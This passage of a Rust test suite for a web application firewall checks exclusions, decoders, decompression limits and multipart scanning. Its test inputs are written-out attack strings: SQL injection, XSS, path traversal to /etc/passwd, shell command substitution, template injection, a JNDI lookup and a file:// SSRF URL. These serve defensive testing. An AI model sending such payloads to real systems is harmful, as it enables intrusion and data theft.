            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: Some("detect"),
            version: None,
            authority: None,
        });
        assert!(matches!(v, WafVerdict::Detect { .. }));
    }

    /// An exclusion scoped to a query argument lifts its rules from that
    /// argument's value alone: a search over attacks can be asked for
    /// "/etc/passwd" and "' OR 1=1", while the path and every other argument
    /// are still read by every rule; without the exclusion the search is
    /// refused
    #[test]
    fn an_exclusion_scoped_to_an_argument_lifts_that_argument_alone() {
        let headers = browser_headers();
        let ask = |engine: &WafEngine, query: &str| {
            engine.inspect(&WafRequest {
                method: "GET",
                path: "/bot-threat/events",
                query,
                headers: &headers,
                body: None,
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            })
        };
        let searches = [
            "window=7d&q=/etc/passwd",
            "q=%27%20OR%201%3D1--&window=7d",
            "q=../../etc/passwd",
        ];
        let plain = engine();
        for q in searches {
            let v = ask(&plain, q);
            assert!(
                blocked(&v),
                "without the exclusion {q}: got {}",
                rule_of(&v)
            );
        }

        let mut cfg = config();
        cfg.exclusions = vec![WafExclusion {
            path: "^/bot-threat/events$".to_string(),
            host: None,
            rules: Vec::new(),
            categories: vec!["path-traversal".into(), "sqli".into(), "xss".into()],
            args: vec!["q".into()],
        }];
        let engine = WafEngine::new(&cfg);
        for q in searches {
            let v = ask(&engine, q);
            assert!(!blocked(&v), "{q}: got {}", rule_of(&v));
        }
        // Every other argument is read by every rule
        for q in ["q=x&window=/etc/passwd", "q=ok&sort=%27%20OR%201%3D1--"] {
            let v = ask(&engine, q);
            assert!(blocked(&v), "{q}: got {}", rule_of(&v));
        }
    }

    /// Tuning a false positive used to mean switching a whole category off for
    /// the entire site.
    #[test]
    fn exclusions_suppress_a_rule_on_one_path_only() {
        let mut cfg = config();
        cfg.exclusions = vec![WafExclusion {
            path: "^/api/graphql".to_string(),
            host: None,
            rules: vec!["PQW-NOSQL-001".to_string()],
            categories: Vec::new(),
            args: Vec::new(),
        }];
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let query = "filter[$ne]=1";

        let excluded = engine.inspect(&WafRequest {
            method: "POST",
            path: "/api/graphql",
            query,
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(excluded, WafVerdict::Allow),
            "the excluded rule must not fire on the excluded path, got {}",
            rule_of(&excluded)
        );

        let elsewhere = engine.inspect(&WafRequest {
            method: "POST",
            path: "/api/users",
            query,
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            blocked(&elsewhere),
            "the exclusion must not apply to other paths"
        );
    }

    #[test]
    fn exclusions_can_suppress_a_whole_category() {
        let mut cfg = config();
        cfg.exclusions = vec![WafExclusion {
            host: None,
            path: "^/regex/".to_string(),
            rules: Vec::new(),
            categories: vec!["xss".to_string()],
            args: Vec::new(),
        }];
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/regex/tester",
            query: "pattern=<script>",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "the xss category must be suppressed on this path, got {}",
            rule_of(&v)
        );
    }

    /// An exclusion with a host applies on that host alone, whether the host
    /// arrives as an HTTP/2 or HTTP/3 authority or as an HTTP/1.1 Host header
    /// (with or without a port), and on no other site behind the node.
    #[test]
    fn an_exclusion_with_a_host_applies_on_that_host_only() {
        let mut cfg = config();
        cfg.exclusions = vec![WafExclusion {
            path: "^/encrypt$".to_string(),
            host: Some(r"^api\.example\.com$".to_string()),
            rules: Vec::new(),
            categories: vec!["xss".to_string()],
            args: Vec::new(),
        }];
        let engine = WafEngine::new(&cfg);
        let inspect = |authority: Option<&str>, host_header: Option<&str>| {
            let mut headers = browser_headers();
            if let Some(h) = host_header {
                headers.insert(http::header::HOST, h.parse().unwrap());
            }
            engine.inspect(&WafRequest {
                method: "GET",
                path: "/encrypt",
                query: "data=<script>alert(1)</script>",
                headers: &headers,
                body: None,
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority,
            })
        };
        for (authority, host_header) in [
            (Some("api.example.com"), None),
            (Some("api.example.com:443"), None),
            (None, Some("api.example.com")),
            (None, Some("api.example.com:8443")),
        ] {
            let v = inspect(authority, host_header);
            assert!(
                matches!(v, WafVerdict::Allow),
                "excluded on {authority:?}/{host_header:?}, got {}",
                rule_of(&v)
            );
        }
        for (authority, host_header) in [
            (Some("www.example.com"), None),
            (None, Some("www.example.com")),
            (None, None),
        ] {
            assert!(
                blocked(&inspect(authority, host_header)),
                "not excluded on {authority:?}/{host_header:?}"
            );
        }
        // A host pattern that does not compile applies the exclusion nowhere
        cfg.exclusions[0].host = Some("(".to_string());
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        assert!(blocked(&engine.inspect(&WafRequest {
            method: "GET",
            path: "/encrypt",
            query: "data=<script>alert(1)</script>",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: Some("api.example.com"),
        })));
    }

    /// Rules used to be named by the first 40 characters of their own regex, so
    /// every log line moved when a pattern was edited.
    #[test]
    fn verdicts_carry_a_stable_rule_identifier() {
        let mut headers = HeaderMap::new();
        headers.insert("user-agent", "sqlmap/1.7".parse().unwrap());
        let v = engine().inspect(&req("GET", "/", &headers));
        assert_eq!(rule_of(&v), "bad-bot-ua:PQW-BOT-001");
    }

    #[test]
    fn counters_track_verdicts_and_rules() {
        let engine = engine();
        let mut headers = HeaderMap::new();
        headers.insert("user-agent", "sqlmap/1.7".parse().unwrap());
        engine.inspect(&req("GET", "/", &headers));
        engine.inspect(&req("GET", "/", &browser_headers()));

        let stats = engine.stats();
        assert_eq!(stats.inspected, 2);
        assert_eq!(stats.blocked, 1);
        assert_eq!(stats.allowed, 1);
        let hit = stats
            .rules
            .iter()
            .find(|r| r.id == "PQW-BOT-001")
            .expect("the matched rule must appear in the snapshot");
        assert_eq!(hit.hits, 1);
        assert_eq!(hit.category, "bad-bot-ua");
        assert!(
            stats.rules.iter().all(|r| r.hits > 0),
            "rules that never matched must be omitted from the snapshot"
        );
    }

    /// A disabled category keeps its metadata slot so rule indices — and
    /// therefore metric series — stay stable across a config change.
    #[test]
    fn disabling_a_category_does_not_renumber_rules() {
        let mut cfg = config();
        cfg.sqli = false;
        assert_eq!(
            WafEngine::new(&cfg).rule_count(),
            engine().rule_count(),
            "rule indices must not shift when a category is switched off"
        );
    }

    #[test]
    fn disabled_category_stops_matching() {
        let mut cfg = config();
        cfg.xss = false;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/search",
            query: "q=<script>alert(1)</script>",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "xss=false must disable the category"
        );
    }

    // ------------------------------------------------------------------
    // Decoder units
    // ------------------------------------------------------------------

    #[test]
    fn percent_decoding_stops_at_a_fixpoint() {
        assert_eq!(percent_decode_iterative("%2527", 3), "'");
        assert_eq!(percent_decode_iterative("plain", 3), "plain");
        // Bounded: one more layer than the budget stays encoded rather than
        // looping forever on a decoding bomb.
        assert_eq!(percent_decode_iterative("%25252527", 2), "%2527");
    }

    #[test]
    fn entity_and_json_decoders_round_trip() {
        assert_eq!(html_entity_decode("&#x3c;a&#62;&amp;"), "<a>&");
        assert_eq!(html_entity_decode("plain & simple"), "plain & simple");
        assert_eq!(json_unescape(r"\u003cb\u003e"), "<b>");
        // Surrogate pair — a lone half must not be mistaken for a character.
        assert_eq!(json_unescape(r"\ud83d\ude00"), "\u{1f600}");
        assert_eq!(json_unescape(r"no escapes here"), "no escapes here");
    }

    #[test]
    fn truncation_never_splits_a_character() {
        let s = "aa€bb";
        for max in 0..=s.len() {
            let t = truncate_on_char_boundary(s, max);
            assert!(t.len() <= max || max > s.len());
            assert!(s.starts_with(t));
        }
    }

    // ------------------------------------------------------------------
    // Gaps closed after the black-box pentest run
    // ------------------------------------------------------------------

    /// `$(id)` in a parameter passed inspection because bare `$(...)` is Low
    /// (it appears in shell docs). A substitution wrapping a known command is
    /// not ambiguous and must block.
    #[test]
    fn command_substitution_of_a_known_command_is_blocked() {
        let headers = browser_headers();
        for q in ["cmd=$(id)", "cmd=`whoami`", "x=${cat}", "y=$( uname -a )"] {
            let v = engine().inspect(&WafRequest {
                method: "GET",
                path: "/run",
                query: q,
                headers: &headers,
                body: None,
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(blocked(&v), "command substitution {q:?} must block");
        }
    }

    /// PHP/Smarty/Twig template injection the Jinja-oriented rules missed.
    #[test]
    fn php_family_template_injection_is_blocked() {
        let headers = browser_headers();
        for q in [
            "t={php}echo 7*7;{/php}",
            "t={$smarty.version}",
            "t={{dump(app)}}",
            "t={/if}",
        ] {
            let v = engine().inspect(&WafRequest {
                method: "GET",
                path: "/tpl",
                query: q,
                headers: &headers,
                body: None,
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(blocked(&v), "PHP-family SSTI {q:?} must block");
        }
    }

    /// Fullwidth `<script>` (U+FF1C/FF1E) is folded to ASCII before matching.
    #[test]
    fn fullwidth_xss_is_folded_and_blocked() {
        let headers = browser_headers();
        // %EF%BC%9C = U+FF1C, %EF%BC%9E = U+FF1E.
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/s",
            query: "q=%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "fullwidth-encoded XSS must block");
    }

    /// IIS-style `%uXXXX` escapes are decoded before matching.
    #[test]
    fn percent_u_encoded_xss_is_blocked() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/s",
            query: "q=%u003cscript%u003ealert(1)%u003c/script%u003e",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "%u-encoded XSS must block");
    }

    #[test]
    fn decoder_units_for_new_forms() {
        assert_eq!(percent_u_decode("%u003cb%u003e"), "<b>");
        assert_eq!(percent_u_decode("plain"), "plain");
        assert_eq!(fold_fullwidth("\u{ff1c}script\u{ff1e}"), "<script>");
        assert_eq!(fold_fullwidth("ascii"), "ascii");
    }

    /// A gzip'd request body carrying an attack must be decompressed and
    /// blocked. Compressed, the raw bytes are entropy and match nothing — the
    /// bypass this closes.
    #[test]
    fn gzip_encoded_body_attack_is_decompressed_and_blocked() {
        use std::io::Write;
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(br#"{"q":"<script>alert(1)</script>"}"#)
            .unwrap();
        let gz = enc.finish().unwrap();

        let mut headers = browser_headers();
        headers.insert("content-encoding", "gzip".parse().unwrap());
        headers.insert("content-type", "application/json".parse().unwrap());
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api/x",
            query: "",
            headers: &headers,
            body: Some(&gz),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            blocked(&v),
            "gzip'd XSS body must be decompressed and blocked"
        );
        assert!(
            rule_of(&v).starts_with("xss:"),
            "must block via an XSS rule (proof of decompression), not raw-stream byte noise; got {}",
            rule_of(&v)
        );
    }

    /// deflate (zlib) encoding path.
    #[test]
    fn deflate_encoded_body_attack_is_blocked() {
        use std::io::Write;
        let mut enc = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(b"id=1' OR 1=1--").unwrap();
        let z = enc.finish().unwrap();
        let mut headers = browser_headers();
        headers.insert("content-encoding", "deflate".parse().unwrap());
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api/x",
            query: "",
            headers: &headers,
            body: Some(&z),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "deflate'd SQLi body must be blocked");
    }

    /// A benign gzip'd body must still pass once decompressed — decompression
    /// must not turn ordinary compressed traffic into a false positive.
    #[test]
    fn gzip_encoded_benign_body_is_allowed() {
        use std::io::Write;
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(br#"{"name":"alice","tier":2,"note":"hello world"}"#)
            .unwrap();
        let gz = enc.finish().unwrap();
        let mut headers = browser_headers();
        headers.insert("content-encoding", "gzip".parse().unwrap());
        headers.insert("content-type", "application/json".parse().unwrap());
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api/x",
            query: "",
            headers: &headers,
            body: Some(&gz),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "benign gzip body must pass, got {}",
            rule_of(&v)
        );
    }

    /// A compression bomb must not exhaust memory: decompression is capped, and
    /// whatever fits in the cap is still scanned (so a payload in the first
    /// megabyte is caught, and a bomb is truncated rather than expanded whole).
    #[test]
    fn decompression_is_bounded() {
        // 8 MiB of 'A' compresses tiny; cap the scan at 64 KiB.
        use std::io::Write;
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(&vec![b'A'; 8 * 1024 * 1024]).unwrap();
        let gz = enc.finish().unwrap();
        let out = decompress_bounded(&gz, "gzip", 64 * 1024);
        let out = out.expect("bounded decode should return the capped prefix");
        assert!(
            out.len() <= 64 * 1024,
            "output must be capped, got {}",
            out.len()
        );
    }

    #[test]
    fn a_coding_on_a_second_content_encoding_line_is_decoded() {
        use std::io::Write;
        let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        gz.write_all(br#"{"q":"<script>alert(1)</script>"}"#)
            .unwrap();
        let body = gz.finish().unwrap();
        let mut headers = browser_headers();
        headers.insert(
            http::header::CONTENT_TYPE,
            "application/json".parse().unwrap(),
        );
        headers.append(http::header::CONTENT_ENCODING, "identity".parse().unwrap());
        headers.append(http::header::CONTENT_ENCODING, "gzip".parse().unwrap());
        assert_eq!(
            crate::request_encoding::content_encoding(&headers).as_deref(),
            Some("identity, gzip")
        );
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/submit",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            blocked(&v),
            "the gzip body is read decoded, got {}",
            rule_of(&v)
        );
        // A chain is decoded in reverse, each layer bounded
        let mut inner = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        inner.write_all(b"hello").unwrap();
        let mut outer = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        outer.write_all(&inner.finish().unwrap()).unwrap();
        assert_eq!(
            decompress_bounded(&outer.finish().unwrap(), "gzip, deflate", 1 << 20).as_deref(),
            Some(&b"hello"[..])
        );
        assert!(decompress_bounded(b"x", "gzip, frobnicate", 1 << 20).is_none());
    }

    /// A field is read as a multipart parser reads it, however its
    /// Content-Disposition is spelled, and its content is what the rules see
    #[test]
    fn a_multipart_field_is_scanned_however_it_is_dressed() {
        let sqli = "1' UNION SELECT password FROM users--";
        let view =
            |body: String| String::from_utf8(multipart_text_view(body.as_bytes(), "b")).unwrap();
        // A parameter whose value says filename=
        let v = view(format!(
            "--b\r\nContent-Disposition: form-data; name=\"q\"; dummy=\"filename=\"\r\n\r\n{sqli}\r\n--b--\r\n"
        ));
        assert!(v.contains(sqli), "{v}");
        // A real file part (binary type) keeps its payload out
        let v = view(
            "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.bin\"\r\nContent-Type: application/octet-stream\r\n\r\nopaque\r\n--b--\r\n".into(),
        );
        assert!(!v.contains("opaque"), "{v}");
        // A boundary inside a line is content, not a delimiter
        let v = view(format!(
            "--b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nx--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x\"\r\nContent-Type: image/png\r\n\r\n{sqli}\r\n--b--\r\n"
        ));
        assert!(v.contains(sqli), "{v}");
        // A boundary that is not in the body: the body is scanned whole
        let v = view(format!(
            "--other\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n{sqli}\r\n--other--\r\n"
        ));
        assert!(v.contains(sqli), "{v}");
        assert!(disposition_names_a_file(
            " form-data; name=\"f\"; filename*=UTF-8''a.txt"
        ));
        assert!(!disposition_names_a_file(" form-data; name=\"filename=x\""));
    }

    #[test]
    fn decompress_bounded_handles_gzip_cli_output() {
        // Bytes identical to what the `gzip` CLI emits (has FNAME=0, OS byte).
        use std::io::Write;
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(br#"{"name":"alice"}"#).unwrap();
        let gz = enc.finish().unwrap();
        let out = decompress_bounded(&gz, "gzip", 1024).expect("gzip must decode");
        assert_eq!(out, br#"{"name":"alice"}"#);
    }

    #[test]
    fn decompress_bounded_rejects_unknown_encoding() {
        assert!(decompress_bounded(b"whatever", "identity", 1024).is_none());
        assert!(decompress_bounded(b"whatever", "", 1024).is_none());
    }

    /// A fullwidth query that is not an attack must still pass — the fold must
    /// not turn ordinary wide-character text into a false positive.
    /// Two bare loopback spellings in prose must not corroborate into a block:
    /// they are Info-severity, so even together they stay under the threshold.
    /// The regression corpus caught this — a doc string naming both `localhost`
    /// and `127.0.0.1` was a 403.
    #[test]
    fn multiple_loopback_mentions_in_prose_do_not_block() {
        let mut cfg = config();
        cfg.ssrf = true;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/docs",
            query: "example=connect to localhost first then 127.0.0.1 and [::1]",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "bare loopback mentions must not self-corroborate into a block, got {}",
            rule_of(&v)
        );
    }

    /// A loopback mention DOES contribute once there is a real fetch vector:
    /// `file://` is High, so `file:///…` next to `localhost` blocks.
    #[test]
    fn loopback_with_a_real_ssrf_vector_blocks() {
        let mut cfg = config();
        cfg.ssrf = true;
        let engine = WafEngine::new(&cfg);
        let headers = browser_headers();
        let v = engine.inspect(&WafRequest {
            method: "GET",
            path: "/fetch",
            query: "url=file:///etc/passwd",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "a file:// SSRF vector must block");
    }

    #[test]
    fn fullwidth_non_attack_text_is_allowed() {
        let headers = browser_headers();
        let v = engine().inspect(&WafRequest {
            method: "GET",
            path: "/s",
            // Fullwidth "ABC123" — folds to ASCII "ABC123", matches no rule.
            query: "q=%EF%BC%A1%EF%BC%A2%EF%BC%A3",
            headers: &headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            matches!(v, WafVerdict::Allow),
            "benign fullwidth text must pass, got {}",
            rule_of(&v)
        );
    }

    // ── multipart/form-data: only the text-bearing parts are regex-scanned ──

    fn multipart_headers() -> HeaderMap {
        let mut h = browser_headers();
        h.insert(
            "content-type",
            "multipart/form-data; boundary=----pqBoundary42"
                .parse()
                .unwrap(),
        );
        h
    }

    fn multipart_body(parts: &[(&str, Option<&str>, &str, &[u8])]) -> Vec<u8> {
        let mut b: Vec<u8> = Vec::new();
        for (name, filename, ctype, payload) in parts {
            b.extend_from_slice(b"------pqBoundary42\r\n");
            match filename {
                Some(f) => b.extend_from_slice(
                    format!(
                        "Content-Disposition: form-data; name=\"{}\"; filename=\"{}\"\r\n",
                        name, f
                    )
                    .as_bytes(),
                ),
                None => b.extend_from_slice(
                    format!("Content-Disposition: form-data; name=\"{}\"\r\n", name).as_bytes(),
                ),
            }
            if !ctype.is_empty() {
                b.extend_from_slice(format!("Content-Type: {}\r\n", ctype).as_bytes());
            }
            b.extend_from_slice(b"\r\n");
            b.extend_from_slice(payload);
            b.extend_from_slice(b"\r\n");
        }
        b.extend_from_slice(b"------pqBoundary42--\r\n");
        b
    }

    /// The regression this exists for: an uploaded PDF/DOCX is opaque bytes, and
    /// matching shell, JNDI and null-byte-traversal patterns against them blocked
    /// roughly a third of real uploads.
    #[test]
    fn multipart_binary_file_part_is_not_text_scanned() {
        let headers = multipart_headers();
        // Byte soup of the kind a DEFLATE stream inside a DOCX produces: a NUL
        // (null-byte traversal), shell metacharacters, and a JNDI lookup.
        let mut payload: Vec<u8> = vec![0x00, 0xba, 0x26, 0x80, 0xae, 0x00];
        payload.extend_from_slice(b"; cat /etc/passwd | sh ${jndi:ldap://x/a}");
        payload.extend_from_slice(&[0x00, 0xff, 0xfe]);
        let body = multipart_body(&[(
            "file",
            Some("report.pdf"),
            "application/pdf",
            payload.as_slice(),
        )]);
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api.php",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(
            !blocked(&v),
            "a binary file part must not be regex-scanned, got {}",
            rule_of(&v)
        );
    }

    /// A DNS message over HTTPS is bytes: its NULs (label ends, zero counts)
    /// are not path traversal, nor is any other binary body's data.
    #[test]
    fn binary_media_bodies_are_not_text_scanned() {
        // A query for example.com A, as RFC 8484 clients POST it
        let dns: &[u8] = &[
            0x00, 0x00, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x07, b'e',
            b'x', b'a', b'm', b'p', b'l', b'e', 0x03, b'c', b'o', b'm', 0x00, 0x00, 0x01, 0x00,
            0x01,
        ];
        for ct in [
            "application/dns-message",
            "application/octet-stream",
            "image/png",
            "application/grpc+proto",
            "Application/Octet-Stream; charset=binary",
        ] {
            let mut headers = browser_headers();
            headers.insert("content-type", ct.parse().unwrap());
            let v = engine().inspect(&WafRequest {
                method: "POST",
                path: "/upload",
                query: "",
                headers: &headers,
                body: Some(dns),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(
                !blocked(&v),
                "{ct}: a binary body is not text, got {}",
                rule_of(&v)
            );
        }
    }

    /// A text type keeps every text rule: a NUL in a form body is still one.
    #[test]
    fn a_nul_in_a_text_body_is_still_refused() {
        let mut headers = browser_headers();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/upload",
            query: "",
            headers: &headers,
            body: Some(b"file=../../etc/passwd\x00.png"),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "a NUL in a text body is still an attack");
        assert!(!is_binary_media_type("application/json"));
        assert!(!is_binary_media_type("text/plain"));
        assert!(!is_binary_media_type(""));
        assert!(is_binary_media_type("video/mp4"));
    }

    /// Narrowing the scan must not blind the WAF to ordinary form fields.
    #[test]
    fn multipart_text_field_is_still_scanned() {
        let headers = multipart_headers();
        let body = multipart_body(&[
            ("operation", None, "", b"'; DROP TABLE users--"),
            (
                "file",
                Some("a.pdf"),
                "application/pdf",
                &[0x00, 0x01, 0x02],
            ),
        ]);
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api.php",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "injection in a text field must still block");
    }

    /// The filename is attacker-controlled and stays in scope.
    #[test]
    fn multipart_malicious_filename_is_still_scanned() {
        let headers = multipart_headers();
        let body = multipart_body(&[(
            "file",
            Some("../../../../etc/passwd"),
            "application/pdf",
            &[0x25, 0x50, 0x44, 0x46],
        )]);
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api.php",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "a traversal filename must still block");
    }

    /// A file part that declares a text type is still worth scanning.
    #[test]
    fn multipart_text_file_part_is_still_scanned() {
        let headers = multipart_headers();
        let body = multipart_body(&[(
            "file",
            Some("payload.html"),
            "text/html",
            b"<script>alert(1)</script>",
        )]);
        let v = engine().inspect(&WafRequest {
            method: "POST",
            path: "/api.php",
            query: "",
            headers: &headers,
            body: Some(&body),
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        });
        assert!(blocked(&v), "a text/* file part must still be scanned");
    }

    #[test]
    fn multipart_boundary_is_parsed() {
        assert_eq!(
            multipart_boundary("multipart/form-data; boundary=----abc").as_deref(),
            Some("----abc")
        );
        assert_eq!(
            multipart_boundary("MULTIPART/FORM-DATA; BOUNDARY=\"q1\"").as_deref(),
            Some("q1")
        );
        assert_eq!(multipart_boundary("application/json"), None);
        assert_eq!(multipart_boundary("multipart/form-data"), None);
    }
}
